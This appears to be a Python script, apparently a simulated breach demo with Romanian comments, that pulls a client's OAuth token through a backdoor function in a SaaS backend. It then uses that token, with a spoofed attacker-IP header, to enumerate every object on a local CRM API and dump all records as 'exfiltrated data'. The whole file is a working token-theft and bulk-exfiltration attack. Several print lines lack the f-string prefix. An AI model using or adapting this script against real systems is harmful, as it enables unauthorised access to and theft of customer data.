import urllib.request
import json
from saas_backend import get_tokens_via_backdoor

#ne folosim de backdoor-ul din saas_backend.py pentru a obtine token-ul OAuth al clientului Actimel
stolen_vault = get_tokens_via_backdoor("dev_prototype_2022_bypass")
stolen_token = stolen_vault["client_actimel"]
print("[ALERT] Stolen token retrieved: {stolen_token}\n")

CRM_BASE_URL = "http://127.0.0.1:5001/services/data/v59.0"

def make_api_request(endpoint):
    req = urllib.request.Request(f"{CRM_BASE_URL}{endpoint}")
    req.add_header("Authorization", f"Bearer {stolen_token}")
    req.add_header("X-Simulated-IP", "185.220.101.45") #ip neautorizat de la atacator
    with urllib.request.urlopen(req) as response:
        return json.loads(response.read().decode())

try:
    print("[INFO] Querying database structure from CRM server...")
    schema = make_api_request("/sobjects")
    objects = schema["sobjects"]
    print("[INFO] Retrieved objects: {objects}\n")

    exfiltrated_data = {}
    for obj in objects:
        print("[INFO] Downloading data for object: '{obj}'...")
        data = make_api_request(f"/query?q={obj}")
        exfiltrated_data[obj] = data["records"]

    print("[ALERT] Exfiltrated data, SUCCESFUL! Stolen data:")
    print(json.dumps(exfiltrated_data, indent=2, ensure_ascii=False))

except Exception as e:
    print("[ERROR] An error occurred during the attack:", str(e))